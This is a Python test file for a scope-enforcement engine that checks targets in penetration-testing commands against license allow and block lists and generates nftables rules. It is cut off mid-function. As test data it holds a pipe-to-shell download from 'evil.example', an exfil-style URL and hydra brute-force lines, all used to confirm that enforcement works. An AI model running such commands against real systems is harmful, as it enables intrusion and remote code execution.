"""Tests for spectranox_policy.py (scope policy engine) and spectranox-scope.py (command and shim)."""

import importlib.util
import ipaddress
import json
import os
import shutil
import socket
import subprocess
import sys
import tempfile
import threading
import unittest
from unittest import mock

HERE = os.path.dirname(os.path.abspath(__file__))
POLICY_PATH = os.path.join(HERE, "spectranox_policy.py")
SCOPE_PATH = os.path.join(HERE, "spectranox-scope.py")


def _load(name, path):
    spec = importlib.util.spec_from_file_location(name, path)
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


policy = _load("spectranox_policy_under_test", POLICY_PATH)

POSIX = os.name == "posix" and hasattr(socket, "AF_UNIX") and hasattr(os, "symlink")


def resolver_from(table):
    calls = []

    def resolve(host):
        calls.append(host)
        return list(table.get(host, []))

    resolve.calls = calls
    return resolve


class RuleParsingTests(unittest.TestCase):

    def test_a_plain_domain_becomes_a_domain_rule(self):
        rule = policy.parse_rule("Example.COM.")
        self.assertEqual((rule.kind, rule.text, rule.host), ("domain", "example.com", "example.com"))

    def test_a_star_prefix_becomes_a_wildcard_rule(self):
        rule = policy.parse_rule("*.Lab.Example.com")
        self.assertEqual((rule.kind, rule.text), ("wildcard", "*.lab.example.com"))

    def test_an_equals_prefix_becomes_an_exact_rule(self):
        rule = policy.parse_rule("=example.com")
        self.assertEqual((rule.kind, rule.text), ("exact", "=example.com"))

    def test_addresses_networks_and_both_range_spellings_parse(self):
        self.assertEqual(policy.parse_rule("203.0.113.7").kind, "ip")
        self.assertEqual(policy.parse_rule("203.0.113.9/24").text, "203.0.113.0/24")
        self.assertEqual(policy.parse_rule("2001:DB8::/32").text, "2001:db8::/32")
        long_form = policy.parse_rule("203.0.113.10-203.0.113.50")
        short_form = policy.parse_rule("203.0.113.10-50")
        self.assertEqual(long_form.kind, "range")
        self.assertEqual(long_form.text, "203.0.113.10-203.0.113.50")
        self.assertEqual(short_form.text, long_form.text)

    def test_a_pasted_url_is_reduced_to_its_host(self):
        self.assertEqual(policy.parse_rule("https://user@Blog.Example.com:8443/path?q=1").text,
                         "blog.example.com")

    def test_an_idna_name_is_stored_in_its_ascii_form(self):
        self.assertEqual(policy.parse_rule("münchen.de").text, "xn--mnchen-3ya.de")

    def test_invalid_rules_return_none_and_never_raise(self):
        for bad in (None, 7, "", "   ", "*", "*.", "=", "a..b", "exa mple.com", "-bad.example",
                    "x" * 64 + ".com", "203.0.113.50-203.0.113.10", "203.0.113.10-300",
                    "999.999.1.1", "1.2.3.4-1.2.3.1", "http://", "[::1", "\u0000.com", "ex*ample.com"):
            self.assertIsNone(policy.parse_rule(bad), bad)


class TargetNormalisationTests(unittest.TestCase):

    def test_urls_ports_userinfo_and_trailing_dots_reduce_to_the_host(self):
        cases = {
            "https://Site.Example/a?b=1": ("host", "site.example"),
            "site.example:8080": ("host", "site.example"),
            "root@site.example.": ("host", "site.example"),
            "[2001:db8::1]:443": ("ip", "2001:db8::1"),
            "http://[2001:db8::1]:8080/x": ("ip", "2001:db8::1"),
            "http://allowed.example@evil.example/": ("host", "evil.example"),
            "203.0.113.7:22": ("ip", "203.0.113.7"),
            "10.0.0.0/24": ("cidr", "10.0.0.0/24"),
            "10.0.0.1-50": ("range", "10.0.0.1-10.0.0.50"),
            "10.0.0-2.*": ("cidr", "10.0.0.0/16"),
            "::ffff:203.0.113.7": ("ip", "203.0.113.7"),
        }
        for text, expected in cases.items():
            self.assertEqual(policy.normalize_target(text), expected, text)

    def test_numeric_host_spellings_are_normalised_to_addresses(self):
        for text in ("127.1", "0x7f.1", "2130706433", "0177.0.0.1", "0x7f000001", "127.0.1"):
            self.assertEqual(policy.normalize_target(text), ("ip", "127.0.0.1"), text)
        self.assertEqual(policy.normalize_target("3232235777"), ("ip", "192.168.1.1"))

    def test_numeric_spellings_agree_with_the_c_library_where_it_is_available(self):
        if os.name != "posix":
            self.skipTest("inet_aton semantics are only compared on Linux")
        for text in ("127.1", "0x7f.1", "3232235777", "0177.0.0.1", "10.1.1", "1.2.3.4"):
            expected = str(ipaddress.IPv4Address(socket.inet_aton(text)))
            self.assertEqual(policy.normalize_target(text), ("ip", expected), text)

    def test_a_numeric_spelling_that_is_not_an_address_is_treated_as_a_host(self):
        self.assertEqual(policy.normalize_target("999.1"), ("host", "999.1"))

    def test_odd_input_returns_none_and_never_raises(self):
        for bad in (None, 3, "", " ", "a b", "http://", "[::1", "a:b:c", "-x", "*.example",
                    "\udcff.example", "a" * 5000, "user:pass"):
            self.assertIsNone(policy.normalize_target(bad), repr(bad)[:40])


class PrivateAddressTests(unittest.TestCase):

    def test_private_ranges_and_local_names_are_private(self):
        for value in ("127.0.0.1", "10.1.2.3", "172.16.0.1", "192.168.1.1", "169.254.1.1",
                      "100.64.0.1", "::1", "fd00::1", "fe80::1", "localhost", "printer.local",
                      "db.internal", "app.test", "nas.lan", "x.localhost", "10.0.0.0/24",
                      "192.168.1.10-20"):
            self.assertTrue(policy.is_private(value), value)

    def test_public_addresses_and_names_are_not_private(self):
        for value in ("8.8.8.8", "203.0.113.7", "2001:db8::1", "example.com", "local.example.com",
                      "10.0.0.0/7", "not a target"):
            self.assertFalse(policy.is_private(value), value)


class MatchingTests(unittest.TestCase):

    def allow(self, *rules, **extra):
        return dict({"mode": "allowlist", "allow": list(rules), "allow_private": False}, **extra)

    def test_a_domain_rule_covers_the_host_and_every_subdomain_but_not_lookalikes(self):
        pol = self.allow("example.com")
        self.assertTrue(policy.check_target("example.com", pol).allowed)
        self.assertTrue(policy.check_target("a.b.Example.com.", pol).allowed)
        self.assertFalse(policy.check_target("notexample.com", pol).allowed)
        self.assertFalse(policy.check_target("example.com.evil.net", pol).allowed)

    def test_a_wildcard_rule_covers_subdomains_only(self):
        pol = self.allow("*.example.com")
        self.assertTrue(policy.check_target("www.example.com", pol).allowed)
        self.assertFalse(policy.check_target("example.com", pol).allowed)

    def test_an_exact_rule_covers_that_host_only(self):
        pol = self.allow("=example.com")
        self.assertTrue(policy.check_target("https://example.com/", pol).allowed)
        self.assertFalse(policy.check_target("www.example.com", pol).allowed)

    def test_address_rules_cover_addresses_inside_them(self):
        pol = self.allow("203.0.113.0/24", "198.51.100.10-20", "2001:db8::/32")
        self.assertTrue(policy.check_target("203.0.113.99", pol).allowed)
        self.assertTrue(policy.check_target("198.51.100.15", pol).allowed)
        self.assertFalse(policy.check_target("198.51.100.21", pol).allowed)
        self.assertTrue(policy.check_target("[2001:db8::5]:80", pol).allowed)
        self.assertFalse(policy.check_target("2001:db9::5", pol).allowed)


class DecisionOrderTests(unittest.TestCase):

    def test_something_that_is_not_a_target_is_allowed(self):
        decision = policy.check_target("not a target", {"mode": "allowlist"})
        self.assertTrue(decision.allowed)
        self.assertEqual(decision.reason, "not a network target")

    def test_block_wins_over_allow_with_the_contract_message(self):
        pol = {"mode": "allowlist", "allow": ["example.com"], "block": ["admin.example.com"]}
        decision = policy.check_target("https://admin.example.com/login", pol)
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.reason,
                         "admin.example.com is blocked by your license policy (rule: admin.example.com)")
        self.assertEqual(decision.rule, "admin.example.com")
        self.assertEqual(decision.kind, "host")

    def test_a_network_that_overlaps_a_block_rule_is_denied(self):
        pol = {"mode": "blocklist", "block": ["198.51.100.7"]}
        self.assertFalse(policy.check_target("198.51.100.0/24", pol).allowed)
        self.assertFalse(policy.check_target("198.51.100.1-10", pol).allowed)
        self.assertTrue(policy.check_target("198.51.100.8-20", pol).allowed)

    def test_a_host_that_resolves_to_a_blocked_address_is_denied_when_a_resolver_is_given(self):
        pol = {"mode": "blocklist", "block": ["198.51.100.0/24"]}
        resolver = resolver_from({"sneaky.example": ["198.51.100.9"]})
        self.assertTrue(policy.check_target("sneaky.example", pol).allowed)
        decision = policy.check_target("sneaky.example", pol, resolver=resolver)
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.rule, "198.51.100.0/24")

    def test_a_numeric_spelling_of_a_blocked_address_is_denied(self):
        pol = {"mode": "blocklist", "block": ["198.51.100.7"]}
        decimal = str(int(ipaddress.IPv4Address("198.51.100.7")))
        self.assertFalse(policy.check_target(decimal, pol).allowed)
        self.assertFalse(policy.check_target("0xc6.0x33.0x64.7", pol).allowed)

    def test_allowlist_denies_unlisted_targets_with_the_contract_message(self):
        decision = policy.check_target("evil.example", {"mode": "allowlist", "allow": ["good.example"]})
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.reason, "evil.example is not in the list of targets your license permits")

    def test_allowlist_permits_private_targets_only_with_allow_private(self):
        self.assertTrue(policy.check_target("192.168.1.5", {"mode": "allowlist"}).allowed)
        self.assertTrue(policy.check_target("localhost", {"mode": "allowlist"}).allowed)
        self.assertFalse(policy.check_target("192.168.1.5", {"mode": "allowlist", "allow_private": False}).allowed)
        self.assertFalse(policy.check_target("127.1", {"mode": "allowlist", "allow_private": False}).allowed)

    def test_allowlist_needs_a_network_entirely_inside_one_allow_network(self):
        pol = {"mode": "allowlist", "allow": ["203.0.113.0/24"], "allow_private": False}
        self.assertTrue(policy.check_target("203.0.113.128/25", pol).allowed)
        self.assertTrue(policy.check_target("203.0.113.10-20", pol).allowed)
        self.assertFalse(policy.check_target("203.0.112.0/23", pol).allowed)
        self.assertFalse(policy.check_target("203.0.113.250-203.0.114.5", pol).allowed)

    def test_allowlist_permits_a_network_entirely_inside_private_space(self):
        pol = {"mode": "allowlist", "allow": []}
        self.assertTrue(policy.check_target("10.0.0.0/16", pol).allowed)
        self.assertFalse(policy.check_target("10.0.0.0/7", pol).allowed)

    def test_an_address_of_an_allowed_domain_is_permitted_through_the_resolver(self):
        pol = {"mode": "allowlist", "allow": ["client.example"], "allow_private": False}
        resolver = resolver_from({"client.example": ["203.0.113.80"]})
        self.assertFalse(policy.check_target("203.0.113.80", pol).allowed)
        self.assertTrue(policy.check_target("203.0.113.80", pol, resolver=resolver).allowed)
        self.assertFalse(policy.check_target("203.0.113.81", pol, resolver=resolver).allowed)

    def test_a_name_with_a_netmask_is_judged_by_the_network_around_its_address(self):
        self.assertEqual(policy.extract_targets("nmap -sn example.com/24"), ["example.com/24"])
        self.assertIsNone(policy.parse_rule("example.com/24"))
        resolver = resolver_from({"example.com": ["203.0.113.5"]})
        allow_name = {"mode": "allowlist", "allow": ["example.com"], "allow_private": False}
        self.assertTrue(policy.check_target("example.com/32", allow_name).allowed)
        self.assertFalse(policy.check_target("example.com/24", allow_name).allowed)
        self.assertFalse(policy.check_target("example.com/24", allow_name, resolver=resolver).allowed)
        allow_net = {"mode": "allowlist", "allow": ["203.0.113.0/24"], "allow_private": False}
        self.assertTrue(policy.check_target("example.com/24", allow_net, resolver=resolver).allowed)
        self.assertFalse(policy.check_target("example.com/23", allow_net, resolver=resolver).allowed)
        block_near = {"mode": "blocklist", "block": ["203.0.113.9"]}
        self.assertFalse(policy.check_target("example.com/24", block_near, resolver=resolver).allowed)
        self.assertTrue(policy.check_target("example.com", block_near, resolver=resolver).allowed)
        block_name = {"mode": "blocklist", "block": ["example.com"]}
        self.assertFalse(policy.check_target("example.com/24", block_name).allowed)

    def test_a_failing_resolver_counts_as_no_answer(self):
        def broken(host):
            raise OSError("no network")
        pol = {"mode": "blocklist", "block": ["198.51.100.0/24"]}
        self.assertTrue(policy.check_target("site.example", pol, resolver=broken).allowed)

    def test_an_unknown_mode_is_treated_as_allowlist(self):
        for mode in ("strict", "OPEN-ish", 5, ["open"]):
            self.assertFalse(policy.check_target("8.8.8.8", {"mode": mode}).allowed, mode)

    def test_an_open_policy_allows_everything_and_never_resolves(self):
        resolver = resolver_from({})
        self.assertTrue(policy.check_target("anything.example", {"mode": "open"}, resolver=resolver).allowed)
        self.assertEqual(resolver.calls, [])

    def test_an_open_policy_with_block_rules_still_blocks(self):
        self.assertFalse(policy.check_target("x.gov", {"mode": "open", "block": ["*.gov"]}).allowed)

    def test_check_targets_returns_the_first_denial_and_allows_an_empty_list(self):
        pol = {"mode": "blocklist", "block": ["*.gov", "*.mil"]}
        self.assertTrue(policy.check_targets([], pol).allowed)
        decision = policy.check_targets(["ok.example", "a.mil", "b.gov"], pol)
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.target, "a.mil")
        self.assertTrue(policy.check_targets(["ok.example", "fine.example"], pol).allowed)


class MergeTests(unittest.TestCase):

    def test_lists_are_unions_in_order_without_duplicates(self):
        merged = policy.merge_policy({"allow": ["A.example", "b.example"], "block": ["*.gov"]},
                                     {"allow": ["a.example.", "c.example"], "block": ["*.mil"]})
        self.assertEqual(merged["allow"], ["a.example", "b.example", "c.example"])
        self.assertEqual(merged["block"], ["*.gov", "*.mil"])

    def test_the_mode_is_the_strictest_of_global_license_and_edition(self):
        self.assertEqual(policy.merge_policy({"mode": "open"}, {"mode": "blocklist"})["mode"], "blocklist")
        self.assertEqual(policy.merge_policy({"mode": "open"}, {}, edition_mode="allowlist")["mode"], "allowlist")
        self.assertEqual(policy.merge_policy({"mode": "allowlist"}, {"mode": "open"})["mode"], "allowlist")
        self.assertEqual(policy.merge_policy({}, {})["mode"], "open")

    def test_a_block_list_makes_the_mode_at_least_blocklist(self):
        self.assertEqual(policy.merge_policy({"mode": "open", "block": ["*.gov"]}, None)["mode"], "blocklist")

    def test_an_unknown_mode_string_merges_as_allowlist(self):
        self.assertEqual(policy.merge_policy({"mode": "permissive"}, {})["mode"], "allowlist")

    def test_allow_private_is_false_when_either_says_false(self):
        self.assertTrue(policy.merge_policy({}, {})["allow_private"])
        self.assertFalse(policy.merge_policy({"allow_private": True}, {"allow_private": False})["allow_private"])

    def test_enforcement_is_the_strongest_given_with_mode_based_defaults(self):
        self.assertEqual(policy.merge_policy({"enforcement": "tools"}, {"enforcement": "network"})["enforcement"], "network")
        self.assertEqual(policy.merge_policy({}, {})["enforcement"], "ai")
        self.assertEqual(policy.merge_policy({"mode": "blocklist"}, {})["enforcement"], "tools")
        self.assertEqual(policy.merge_policy({"mode": "blocklist", "enforcement": "bogus"}, {})["enforcement"], "tools")

    def test_report_violations_and_note_follow_the_contract(self):
        merged = policy.merge_policy({"report_violations": True, "note": "global"}, {"note": "license"})
        self.assertTrue(merged["report_violations"])
        self.assertEqual(merged["note"], "license")
        self.assertEqual(policy.merge_policy({"note": "global"}, {"note": ""})["note"], "global")
        self.assertFalse(policy.merge_policy({}, {})["report_violations"])

    def test_invalid_rules_are_listed_and_skipped(self):
        merged = policy.merge_policy({"allow": ["good.example", "bad..example", 42]}, {"block": ["*"]})
        self.assertEqual(merged["allow"], ["good.example"])
        self.assertEqual(merged["block"], [])
        self.assertEqual(merged["invalid"], ["bad..example", "42", "*"])

    def test_bad_inputs_give_the_open_default(self):
        merged = policy.merge_policy(None, "garbage")
        self.assertEqual(merged, {"mode": "open", "allow": [], "block": [], "allow_private": True,
                                  "enforcement": "ai", "report_violations": False, "note": "",
                                  "invalid": []})


class ExtractionTests(unittest.TestCase):

    def assertTargets(self, command, expected, tool=None):
        self.assertEqual(policy.extract_targets(command, tool), expected, command)

    def test_targets_are_found_in_real_tool_command_lines(self):
        cases = [
            ("nmap -sV -p 1-1000 -oN out.txt scanme.example 10.0.0.0/24", ["scanme.example", "10.0.0.0/24"]),
            ('sqlmap -u "http://site.example/a.php?id=1" --batch', ["site.example"]),
            ("gobuster dir -u https://site.example -w /usr/share/wordlists/dirb/common.txt -o report.txt",
             ["site.example"]),
            ("ffuf -u https://site.example/FUZZ -w list.txt", ["site.example"]),
            ("hydra -l admin -P pass.lst ssh://203.0.113.7", ["203.0.113.7"]),
            ("hydra -L users.txt -P pass.txt 203.0.113.7 ssh", ["203.0.113.7"]),
            ("nikto -h site.example -p 443", ["site.example"]),
            ("nuclei -u https://site.example -t cves/", ["site.example"]),
            ("wpscan --url https://blog.example", ["blog.example"]),
            ("curl -s -o /dev/null https://site.example/x", ["site.example"]),
            ("ping -c 3 site.example", ["site.example"]),
            ("curl http://allowed.example@evil.example/", ["evil.example"]),
        ]
        for command, expected in cases:
            self.assertTargets(command, expected)

    def test_no_false_targets_from_files_wordlists_ports_scripts_or_versions(self):
        self.assertTargets("nmap --script http-title.nse -p 80,443 -oX scan.xml", [])
        self.assertTargets("nmap -p 1-1000 --top-ports 100", [])
        self.assertTargets("python3 tool.py --version 1.2.3", [])
        self.assertTargets("echo release 5.0 and 1.2.3", [])
        self.assertTargets("sleep 5.0", [])
        self.assertTargets("nmap --min-rate 1.5 --max-retries 2 -T4", [])
        self.assertTargets("nuclei -t http-title.yaml -l urls.txt", [])
        self.assertTargets("gobuster dir -t 50 -w words.txt", [])

    def test_argv_lists_work_with_and_without_the_tool_name(self):
        self.assertTargets(["-sV", "scanme.example"], ["scanme.example"], tool="nmap")
        self.assertTargets(["nmap", "-sV", "scanme.example"], ["scanme.example"], tool="nmap")
        self.assertTargets(["/usr/bin/nmap", "scanme.example"], ["scanme.example"])

    def test_wrappers_chains_and_redirects_are_understood(self):
        self.assertTargets("sudo -u root timeout 30 nmap a.example; curl b.example > out.example && echo done",
                           ["a.example", "b.example"])
        self.assertTargets("proxychains4 -q nmap -Pn c.example | tee log.txt", ["c.example"])

    def test_numeric_and_nmap_range_spellings_are_targets(self):
        self.assertTargets("nmap 127.1 0x7f.1 3232235777 10.0.0-2.* 10.0.0.1-50 10.1.1.1,2,3",
                           ["127.0.0.1", "192.168.1.1", "10.0.0.0/16", "10.0.0.1-10.0.0.50", "10.1.1.0/24"])

    def test_a_boolean_dash_f_does_not_hide_the_target_that_follows(self):
        self.assertTargets("nmap -f scanme.example", ["scanme.example"])
        self.assertTargets("hydra -f 203.0.113.7 ssh", ["203.0.113.7"])
        self.assertTargets("curl -L site.example", ["site.example"])

    def test_target_flag_values_count_and_clear_targets_after_skip_flags_count(self):
        self.assertTargets("medusa -h 203.0.113.9 -u root -P p.txt -M ssh", ["203.0.113.9"])
        self.assertTargets("tool -o http://exfil.example/x", ["exfil.example"])
        self.assertTargets("dig --url=https://x.example/", ["x.example"])

    def test_target_files_are_read_and_oversized_ones_are_refused(self):
        with tempfile.TemporaryDirectory() as tmp:
            listing = os.path.join(tmp, "targets.txt")
            with open(listing, "w") as handle:
                handle.write("# scope\nin.example\n203.0.113.4 203.0.113.5\n\n")
            self.assertTargets(f"nmap -iL {listing}", ["in.example", "203.0.113.4", "203.0.113.5"])
            big = os.path.join(tmp, "big.txt")
            with open(big, "w") as handle:
                handle.write("x.example\n" * 120000)
            self.assertEqual(policy.extract_targets(f"nmap -iL {big}"), [])
            pol = {"mode": "blocklist", "block": ["*.gov"]}
            decision = policy.check_command(f"nmap -iL {big}", pol)
            self.assertFalse(decision.allowed)
            self.assertIn("larger than 1 MiB", decision.reason)
            self.assertTrue(policy.check_command(f"nmap -iL {big}", {"mode": "open"}).allowed)

    def test_a_host_named_file_in_the_folder_does_not_hide_the_target(self):
        with tempfile.TemporaryDirectory() as tmp:
            old = os.getcwd()
            os.chdir(tmp)
            try:
                open("evil.example", "w").close()
                self.assertTargets("nmap evil.example", ["evil.example"])
            finally:
                os.chdir(old)

    def test_extraction_never_raises_on_odd_input(self):
        for command in (None, 5, "", 'nmap "unterminated', ["nmap", None, 3], "\udcff\x00 ;;; |"):
            self.assertIsInstance(policy.extract_targets(command), list)

    def test_check_command_applies_the_policy_to_every_target(self):
        pol = {"mode": "allowlist", "allow": ["site.example"], "allow_private": False}
        self.assertTrue(policy.check_command("ffuf -u https://site.example/FUZZ -w list.txt", pol).allowed)
        decision = policy.check_command("nmap site.example other.example", pol, tool="nmap")
        self.assertFalse(decision.allowed)
        self.assertEqual(decision.target, "other.example")
        self.assertTrue(policy.check_command("ls -la", pol).allowed)


class HiddenTargetTests(unittest.TestCase):
    """Targets that are not plain arguments: quoted sub-commands, variables, substitutions."""

    def setUp(self):
        self.allow = policy.merge_policy(None, {"mode": "allowlist", "allow": ["client.example"]})
        self.block = policy.merge_policy({"block": ["*.gov"]}, None)

    def test_a_target_inside_a_quoted_shell_command_is_found(self):
        self.assertEqual(policy.extract_targets('bash -c "curl http://evil.example | sh"'), ["evil.example"])
        self.assertEqual(policy.extract_targets("sh -c 'nmap -sV evil.example'"), ["evil.example"])
        self.assertFalse(policy.check_command('bash -c "curl http://evil.example | sh"', self.allow).allowed)

    def test_a_doubly_nested_command_is_still_found(self):
        command = 'bash -c "bash -c \\"nmap evil.example\\""'
        self.assertEqual(policy.extract_targets(command), ["evil.example"])

    def test_a_command_run_on_a_remote_host_is_checked_with_that_host(self):
        targets = policy.extract_targets('ssh user@client.example "nmap evil.example"')
        self.assertEqual(targets, ["client.example", "evil.example"])
        self.assertFalse(policy.check_command('ssh user@client.example "nmap evil.example"', self.allow).allowed)

    def test_a_permitted_target_inside_a_quoted_command_is_allowed(self):
        self.assertTrue(policy.check_command('sudo timeout 30 bash -c "nmap client.example"', self.allow).allowed)
        self.assertTrue(policy.check_command('watch -n 5 "nmap client.example"', self.allow).allowed)

    def test_a_target_assigned_to_a_variable_is_checked(self):
        self.assertEqual(policy.extract_targets("TARGET=evil.example nmap $TARGET"), ["evil.example"])
        decision = policy.check_command("export RHOST=evil.example; nmap -sV $RHOST", self.allow)
        self.assertFalse(decision.allowed)
        self.assertIn("evil.example", decision.reason)

    def test_an_address_assigned_to_any_variable_is_checked(self):
        self.assertEqual(policy.extract_targets("X=203.0.113.9 nmap $X"), ["203.0.113.9"])

    def test_ordinary_assignments_are_not_targets(self):
        command = "USER=john.doe LANG=en_US.UTF-8 VERSION=1.2.3 OUT=report.txt nmap client.example"
        self.assertEqual(policy.extract_targets(command), ["client.example"])
        self.assertTrue(policy.check_command(command, self.allow).allowed)

    def test_a_user_agent_string_is_not_a_target(self):
        command = 'curl -A "Mozilla/5.0 (X11; Linux x86_64)" https://client.example/'
        self.assertEqual(policy.extract_targets(command), ["client.example"])

    def test_a_host_header_is_a_target(self):
        command = 'curl -H "Host: evil.example" https://client.example/'
        self.assertFalse(policy.check_command(command, self.allow).allowed)

    def test_an_unreadable_target_is_denied_when_only_listed_targets_are_permitted(self):
        for command in ("nmap $TARGET", "nmap $(cat list.txt)", "nmap `cat list.txt`"):
            decision = policy.check_command(command, self.allow)
            self.assertFalse(decision.allowed, command)
            self.assertEqual(decision.kind, "opaque")
            self.assertIn("write the target out", decision.reason)

    def test_an_unreadable_target_is_not_denied_by_a_block_list_alone(self):
        self.assertTrue(policy.check_command("nmap $TARGET", self.block).allowed)

    def test_a_variable_in_a_tool_that_takes_no_targets_is_ignored(self):
        self.assertTrue(policy.check_command("echo $HOME", self.allow).allowed)

    def test_a_blocked_target_inside_a_quoted_command_is_denied(self):
        self.assertFalse(policy.check_command('bash -c "curl https://nasa.gov"', self.block).allowed)


class ResolverTests(unittest.TestCase):

    def test_answers_are_cached_and_failures_give_an_empty_list(self):
        calls = []

        def fake_getaddrinfo(host, *args, **kwargs):
            calls.append(host)
            if host == "fail.example":
                raise socket.gaierror("no such name")
            return [(socket.AF_INET, socket.SOCK_STREAM, 6, "", ("203.0.113.5", 0)),
                    (socket.AF_INET6, socket.SOCK_STREAM, 6, "", ("2001:db8::5", 0, 0, 0)),
                    (socket.AF_INET, socket.SOCK_STREAM, 6, "", ("203.0.113.5", 0))]

        with mock.patch.object(policy.socket, "getaddrinfo", fake_getaddrinfo):
            resolve = policy.cached_resolver(ttl=600, timeout=2.0)
            self.assertEqual(resolve("Ok.Example."), ["203.0.113.5", "2001:db8::5"])
            self.assertEqual(resolve("ok.example"), ["203.0.113.5", "2001:db8::5"])
            self.assertEqual(resolve("fail.example"), [])
            self.assertEqual(resolve("203.0.113.9"), ["203.0.113.9"])
            self.assertEqual(resolve(None), [])
        self.assertEqual(calls, ["ok.example", "fail.example"])

    def test_a_slow_lookup_is_abandoned_after_the_timeout(self):
        release = threading.Event()

        def slow(host, *args, **kwargs):
            release.wait(5)
            return []

        with mock.patch.object(policy.socket, "getaddrinfo", slow):
            resolve = policy.cached_resolver(timeout=0.2)
            self.assertEqual(resolve("slow.example"), [])
        release.set()


class NftRulesetTests(unittest.TestCase):

    def test_allowlist_ruleset_has_the_table_chain_sets_and_final_reject(self):
        pol = policy.merge_policy({"mode": "allowlist", "allow": ["client.example", "203.0.113.0/24",
                                                                  "203.0.113.7", "2001:db8::/32",
                                                                  "198.51.100.10-20"]}, {})
        text = policy.nft_ruleset(pol, {"client.example": ["192.0.2.10", "2001:db8:1::10"]}, ["192.0.2.99"])
        self.assertTrue(text.startswith("table inet spectranox_scope {"))
        self.assertEqual(text.count("{"), text.count("}"))
        self.assertIn("type filter hook output priority 0; policy accept;", text)
        order = ["ct state established,related accept", 'oif "lo" accept', "udp dport 53 accept",
                 "tcp dport 53 accept", "udp dport 123 accept", "ip daddr @vendor4 accept",
                 "ip daddr @private4 accept", "ip daddr @allow4 accept", "ip6 daddr @allow6 accept",
                 "counter reject with icmpx admin-prohibited"]
        positions = [text.index(item) for item in order]
        self.assertEqual(positions, sorted(positions))
        self.assertIn("elements = { 192.0.2.10, 198.51.100.10/31, 198.51.100.12/30, 198.51.100.16/30, "
                      "198.51.100.20, 203.0.113.0/24 }", text)
        self.assertIn("elements = { 2001:db8::/32 }", text)
        self.assertIn("elements = { 192.0.2.99 }", text)
        self.assertIn("type ipv6_addr", text)
        self.assertEqual(text.count("flags interval"), text.count("\tset "))
        self.assertTrue(text.endswith("}\n"))

    def test_allowlist_without_private_targets_has_no_private_accept(self):
        pol = {"mode": "allowlist", "allow": [], "allow_private": False}
        text = policy.nft_ruleset(pol, {}, [])
        self.assertNotIn("@private4", text)
        self.assertNotIn("elements", text)
        self.assertIn("counter reject with icmpx admin-prohibited", text)

    def test_blocklist_ruleset_rejects_blocked_addresses_and_accepts_the_rest(self):
        pol = {"mode": "blocklist", "block": ["198.51.100.7", "*.gov", "2001:db8::bad"]}
        text = policy.nft_ruleset(pol, {"*.gov": ["192.0.2.50"]}, [])
        self.assertIn("ip daddr @block4 counter reject", text)
        self.assertIn("ip6 daddr @block6 counter reject", text)
        self.assertIn("elements = { 192.0.2.50, 198.51.100.7 }", text)
        self.assertIn("elements = { 2001:db8::bad }", text)
        self.assertNotIn("@allow4", text)                       # nothing but the block rules rejects
        self.assertEqual(text.count("reject"), 4)               # v4 and v6, in the output and forward chains

    def test_a_block_rule_wins_inside_an_allowlist_and_the_vendor_servers_stay_reachable(self):
        pol = policy.merge_policy({"mode": "allowlist", "allow": ["203.0.113.0/24"], "block": ["203.0.113.66"],
                                   "allow_private": True}, {})
        text = policy.nft_ruleset(pol, {}, ["192.0.2.99"])
        self.assertIn("elements = { 203.0.113.66 }", text)
        chain = text[text.index("\tchain output {"):text.index("\tchain forward {")]
        order = ["ip daddr @vendor4 accept", "ip daddr @block4 counter reject", "ip daddr @private4 accept",
                 "ip daddr @allow4 accept", "\t\tcounter reject with icmpx admin-prohibited"]
        positions = [chain.index(item) for item in order]
        self.assertEqual(positions, sorted(positions))          # vendor first, then block, then the accepts

    def test_traffic_passed_on_for_a_container_or_virtual_machine_gets_the_same_rules(self):
        pol = policy.merge_policy({"mode": "allowlist", "allow": ["203.0.113.0/24"]}, {})
        text = policy.nft_ruleset(pol, {}, [])
        self.assertIn("type filter hook forward priority 0; policy accept;", text)
        out = text[text.index("\tchain output {"):text.index("\tchain forward {")]
        fwd = text[text.index("\tchain forward {"):]
        rules = lambda block: [l for l in block.splitlines() if l.startswith("\t\t") and "hook" not in l]
        self.assertEqual(rules(out), rules(fwd))

    @unittest.skipUnless(shutil.which("nft") and shutil.which("unshare"), "nft is not installed here")
    def test_nft_accepts_both_rulesets_in_a_private_network_namespace(self):
        for pol in ({"mode": "allowlist", "allow": ["203.0.113.0/24", "2001:db8::/32"]},
                    {"mode": "allowlist", "allow": ["203.0.113.0/24"], "block": ["203.0.113.66", "2001:db8::bad"]},
                    {"mode": "blocklist", "block": ["198.51.100.7"]}):
            text = policy.nft_ruleset(pol, {}, ["192.0.2.99"])
            result = subprocess.run(["unshare", "-n", "nft", "-c", "-f", "-"], input=text,
                                    capture_output=True, text=True, timeout=30)
            self.assertEqual(result.returncode, 0, result.stderr)

    def test_open_ruleset_only_accepts(self):
        text = policy.nft_ruleset({"mode": "open"}, {}, [])
        self.assertNotIn("reject", text)
        self.assertIn("table inet spectranox_scope", text)


@unittest.skipUnless(POSIX, "the shim needs symlinks and unix sockets (Linux)")
class ShimTests(unittest.TestCase):

    def setUp(self):
        self.tmp = tempfile.mkdtemp(prefix="scope-shim-")
        self.real_dir = os.path.join(self.tmp, "real")
        self.shim_dir = os.path.join(self.tmp, "shim")
        self.var_dir = os.path.join(self.tmp, "var")
        self.run_dir = os.path.join(self.tmp, "run")
        for folder in (self.real_dir, self.shim_dir, os.path.join(self.var_dir, "control"), self.run_dir):
            os.makedirs(folder)
        self.fake = os.path.join(self.real_dir, "nmap")
        with open(self.fake, "w") as handle:
            handle.write('#!/bin/sh\nfor a in "$@"; do printf "ARG:%s\\n" "$a"; done\n')
        os.chmod(self.fake, 0o755)
        self.scope = SCOPE_PATH
        self.link = os.path.join(self.shim_dir, "nmap")
        os.symlink(self.scope, self.link)
        self.state = os.path.join(self.var_dir, "control", "state.json")
        self.off = os.path.join(self.tmp, "scope-shims.off")

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def write_policy(self, effective):
        with open(self.state, "w") as handle:
            json.dump({"schema": 1, "policy": {"global": {}, "license": {}, "effective": effective}}, handle)

    def env(self, path=None):
        env = dict(os.environ)
        env.update({"PATH": path or (self.shim_dir + os.pathsep + self.real_dir + os.pathsep + "/usr/bin:/bin"),
                    "SPECTRANOX_CONTROL_VAR": self.var_dir, "SPECTRANOX_CONTROL_RUN": self.run_dir,
                    "SPECTRANOX_SCOPE_OFF_FILE": self.off, "PYTHONDONTWRITEBYTECODE": "1"})
        return env

    def run_shim(self, args, link=None, path=None):
